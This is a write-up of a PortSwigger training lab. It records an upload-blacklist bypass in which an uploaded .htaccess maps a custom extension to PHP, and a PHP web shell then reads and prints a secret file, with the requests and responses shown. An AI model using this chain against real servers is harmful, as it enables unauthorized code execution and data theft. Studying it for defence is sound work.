# Web shell upload via extension blacklist bypass

<!-- brain:report -->
- **Platform** PortSwigger Web Security Academy
- **Source status** Documented

## Report overview

The avatar upload accepted a file named `.htaccess`. A later response from the avatar directory contained the lab secret.

## Defensive takeaways

- Validate file contents against an approved format list and isolate upload storage from executable code and configuration.
- Check the effective Apache configuration for the upload path. Disable per-directory overrides and script execution there.

## Defensive references

- [File upload validation and isolation](../../../defensive/techniques/file-upload.md)
- [File upload security review](../../../defensive/playbooks/file-upload-review.md)
- [Burp Suite HTTP history for traffic review](../../../defensive/tools/burp-http-history.md)

<!-- /brain:report -->

---

## Lab context

```text
This lab contains a vulnerable image upload function. Certain file extensions are blacklisted, but this defense can be bypassed due to a fundamental flaw in the configuration of this blacklist.

To solve the lab, upload a basic PHP web shell, then use it to exfiltrate the contents of the file /home/carlos/secret. Submit this secret using the button provided in the lab banner.

You can log in to your own account using the following credentials: wiener:peter 
```

## Authenticated avatar upload

Sign in with the lab credentials and open the profile page to find the avatar upload.

### Avatar path in the page markup

The page markup includes the avatar path after an image is uploaded.

```html
<img src="/files/avatars/images.jpeg" class=avatar>
```

### The upload response identifies the server type

The response advertises Apache HTTP Server on Ubuntu.

```text
HTTP/2 200 OK
Date: Thu, 19 Nov 2026 13:49:15 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 132
```

## Per-directory configuration observation

Apache's per-directory configuration was worth checking because the application stored avatars in a dedicated directory.

```apache
 AddType application/x-httpd-php .l33t
```

### The upload response accepts a configuration file

The Burp Suite Repeater response confirmed that the application stored the configuration file in the avatar directory.

```text
HTTP/2 200 OK
Date: Thu, 19 Nov 2026 14:21:56 GMT
Server: Apache/2.4.41 (Ubuntu)
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
X-Frame-Options: SAMEORIGIN
Content-Length: 130
The file avatars/.htaccess has been uploaded.<p><a href="/my-account" title="Return to previous page">« Back to My Account</a></p>
```

## Recorded file and retrieval response

The next upload captured in Burp Suite contained PHP source. The recorded page is stored as [php-secret-reader.php](../../scripts/web-shells/php-secret-reader.php).

```php
<?php $file=fopen("/home/carlos/secret","r"); 
$content = fread($file, filesize("/home/carlos/secret")); 
echo $content; 
?>
```

### Recorded request and response

```text
GET /files/avatars/exfiltration.l33t HTTP/2
```

The response body contained the lab secret.

```text
HTTP/2 200 OK

Date: Thu, 19 Nov 2026 14:33:41 GMT

Server: Apache/2.4.41 (Ubuntu)

Content-Type: text/html; charset=UTF-8

X-Frame-Options: SAMEORIGIN

Content-Length: 32



77ua6fi2OkeA3PKFLIOIHcfdihQgItm7
```

